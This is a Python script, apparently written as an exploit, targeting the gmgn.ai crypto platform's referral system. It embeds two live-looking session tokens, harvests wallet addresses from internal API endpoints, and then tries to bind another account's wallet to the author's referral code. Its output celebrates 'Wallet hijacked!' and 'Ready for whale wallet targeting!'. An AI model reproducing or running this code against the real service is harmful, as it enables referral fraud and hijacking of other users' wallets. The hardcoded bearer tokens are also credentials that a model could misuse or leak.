#!/usr/bin/env python3
"""
gmgn.ai REAL WALLET TEST - Use actual account wallet addresses
"""
import asyncio
import aiohttp
import json


class GmgnRealWalletTest:
    def __init__(self):
        # Fresh tokens
        self.account_a_token = 'eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImVkNDZmMThiLTIwOTItNDc5OC1hNzNjLTFiZjQ5NTU3MzJkMCIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2MzI5MDAsImlhdCI6MTc4MzYzMTEwMCwiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiI3NTRmZDEzZS1iNTUzLTQ1OGEtYTY5ZC01OWZjYzVmZTdhNDQiLCJuYmYiOjE3ODM2MzExMDAsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6IjAwZGFlODcwLTg0OTAtNGQxOS1iZmMwLTM5Y2U0OWU5MDZiNSIsInZlciI6IjEuMCJ9.N2qAq1bP0BGzyXzFq-kw3MuQRLuzS7wx0Nvn_8o4Mc6HyJm5oE5YVnksqwKNiSG2lgaoopJw7YGqg_MQKnsNWg'
        self.account_b_token = 'eyJhbGciOiJFUzI1NiIsInR5cCI6IkpXVCJ9.eyJhdWQiOiJnbWduLmFpL2FjY2VzcyIsImRhdGEiOnsidXNlcl9pZCI6ImQ3ZmQxMmY3LTY4MGYtNGEzMi05YzY5LTcwZmNkZTU0NWQ3YSIsImNsaWVudF9pZCI6ImdtZ25fd2ViXzIwMjYwNzA5LTE5MjAtZjAxYjdlZSIsImRldmljZV9pZCI6ImFjZjg5OGM3LTUwNjMtNGQwZi1iOTkyLWQxZTVkNTY4NDA5ZSIsImZhdGhlcl9pZCI6ImRkZTE4M2U4LWZhYWMtNDExMi1hYmYzLTc5YjQzYTg2Zjg5NCIsImZpbmdlcnByaW50IjoidjFmMTYwODU4OWNmZDU3Yjk1MDQzNDVhYTgyZGNlYTQxMiIsImFwcCI6ImdtZ24iLCJwbGF0Zm9ybSI6IndlYiJ9LCJleHAiOjE3ODM2MzIwNDIsImlhdCI6MTc4MzYzMDI0MiwiaXNzIjoiZ21nbi5haS9zaWduZXIiLCJqdGkiOiJmM2YyODdlNS0wNjRiLTQwNTQtOGJkOS04NzZhM2UzYzIwNDgiLCJuYmYiOjE3ODM2MzAyNDIsInN1YiI6ImdtZ24uYWkvYWNjZXNzIiwidXNlcl9pZCI6ImQ3ZmQxMmY3LTY4MGYtNGEzMi05YzY5LTcwZmNkZTU0NWQ3YSIsInZlciI6IjEuMCJ9.t_48ECT1BKGkubeCtilMkiFAHiizHBDgMW-z2qrxK-5Iupqga9MsbQcTchDsO5k1coQPtGS4_-FA-7l6dGqJxg'
        
        self.base_url = "https://gmgn.ai"
        self.referral_code = "WFgLmx3u"

    def create_headers(self, token):
        return {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Content-Type': 'application/json',
            'Authorization': f'Bearer {token}',
            'Origin': 'https://gmgn.ai',
            'Referer': 'https://gmgn.ai/',
        }

    async def get_account_wallet_addresses(self):
        """Get real wallet addresses from both accounts"""
        print("🔍 DISCOVERING REAL WALLET ADDRESSES")
        
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=30))
        
        wallet_endpoints = [
            "/defi/quotation/v1/invite/get_user_invitation_info_list",
            "/rebate/api/v1/statistic/wallet/total", 
            "/tapi/v1/profile/wallet_list",
            "/defi/quotation/v1/invite/get_tg_invitation_info_list"
        ]
        
        account_wallets = {'A': [], 'B': []}
        
        try:
            # Check Account A
            print("\n📊 Account A wallet discovery:")
            for endpoint in wallet_endpoints:
                try:
                    url = self.base_url + endpoint
                    async with session.get(url, headers=self.create_headers(self.account_a_token)) as resp:
                        if resp.status == 200:
                            data = await resp.text()
                            print(f"   {endpoint}: Status {resp.status}")
                            print(f"      Response: {data[:200]}...")
                            
                            # Extract wallet addresses
                            import re
                            wallets = re.findall(r'0x[a-fA-F0-9]{40}', data)
                            if wallets:
                                account_wallets['A'].extend(wallets)
                                print(f"      Found wallets: {wallets}")
                        else:
                            print(f"   {endpoint}: Status {resp.status}")
                except Exception as e:
                    continue
            
            # Check Account B  
            print("\n📊 Account B wallet discovery:")
            for endpoint in wallet_endpoints:
                try:
                    url = self.base_url + endpoint
                    async with session.get(url, headers=self.create_headers(self.account_b_token)) as resp:
                        if resp.status == 200:
                            data = await resp.text()
                            print(f"   {endpoint}: Status {resp.status}")
                            print(f"      Response: {data[:200]}...")
                            
                            import re
                            wallets = re.findall(r'0x[a-fA-F0-9]{40}', data)
                            if wallets:
                                account_wallets['B'].extend(wallets)
                                print(f"      Found wallets: {wallets}")
                        else:
                            print(f"   {endpoint}: Status {resp.status}")
                except Exception as e:
                    continue
                    
        finally:
            await session.close()
            
        # Remove duplicates
        account_wallets['A'] = list(set(account_wallets['A']))
        account_wallets['B'] = list(set(account_wallets['B']))
        
        print(f"\n🎯 WALLET DISCOVERY RESULTS:")
        print(f"   Account A wallets: {len(account_wallets['A'])} found")
        for wallet in account_wallets['A']:
            print(f"      {wallet}")
        print(f"   Account B wallets: {len(account_wallets['B'])} found") 
        for wallet in account_wallets['B']:
            print(f"      {wallet}")
            
        return account_wallets

    async def test_real_wallet_binding(self, account_wallets):
        """Test binding with real wallet addresses"""
        print("\n🎯 TESTING REAL WALLET BINDING")
        
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=30))
        
        try:
            # If we have Account B wallets, try to bind them to Account A's referral
            if account_wallets['B']:
                target_wallet = account_wallets['B'][0]
                print(f"   Testing: Account A binding Account B's wallet {target_wallet}")
                
                payload = {
                    "chain": "bsc",
                    "from_address": target_wallet,
                    "invite_code": self.referral_code
                }
                
                url = f"{self.base_url}/tapi/v1/fourmeme/bind_invite"
                async with session.post(url, json=payload, headers=self.create_headers(self.account_a_token)) as resp:
                    response_text = await resp.text()
                    
                    print(f"   Bind attempt: Status {resp.status}")
                    print(f"   Response: {response_text}")
                    
                    if resp.status == 200:
                        success_indicators = ['success', 'bind', '"code":0', 'ok']
                        if any(indicator in response_text.lower() for indicator in success_indicators):
                            print(f"   🎉 BINDING SUCCESS! Wallet hijacked!")
                            return True
                            
            # If no Account B wallets, try some common BSC addresses
            else:
                print(f"   No Account B wallets found, testing with common addresses...")
                
                common_wallets = [
                    "0x0000000000000000000000000000000000000001", # Test address
                    "0x000000000000000000000000000000000000dead", # Burn address
                ]
                
                for wallet in common_wallets:
                    payload = {
                        "chain": "bsc", 
                        "from_address": wallet,
                        "invite_code": self.referral_code
                    }
                    
                    url = f"{self.base_url}/tapi/v1/fourmeme/bind_invite"
                    async with session.post(url, json=payload, headers=self.create_headers(self.account_a_token)) as resp:
                        response_text = await resp.text()
                        
                        print(f"   Testing {wallet}: Status {resp.status}")
                        print(f"   Response: {response_text[:150]}...")
                        
                        if resp.status == 200:
                            success_indicators = ['success', 'bind', '"code":0', 'ok']
                            if any(indicator in response_text.lower() for indicator in success_indicators):
                                print(f"   🎉 BINDING SUCCESS! Address accepted!")
                                return True
                                
            return False
            
        finally:
            await session.close()


async def main():
    print("🔥 gmgn.ai REAL WALLET ADDRESS TESTING")
    print("=" * 80)
    print("🎯 MISSION: Find and test with real wallet addresses")
    print("💰 METHOD: Use actual account wallet data")
    print("=" * 80)
    
    tester = GmgnRealWalletTest()
    
    # Phase 1: Discover real wallet addresses
    account_wallets = await tester.get_account_wallet_addresses()
    
    # Phase 2: Test with real addresses
    if account_wallets['A'] or account_wallets['B']:
        success = await tester.test_real_wallet_binding(account_wallets)
        
        if success:
            print(f"\n🎉 REAL WALLET BINDING SUCCESSFUL!")
            print(f"🚨 VULNERABILITY CONFIRMED WITH REAL ADDRESSES!")
            print(f"💰 Ready for whale wallet targeting!")
        else:
            print(f"\n⚠️ Real wallet binding unsuccessful")
            print(f"🔍 May need different approach or addresses")
    else:
        print(f"\n❌ No real wallet addresses discovered")
        print(f"🔍 Accounts may not have connected wallets yet")


if __name__ == "__main__":
    asyncio.run(main())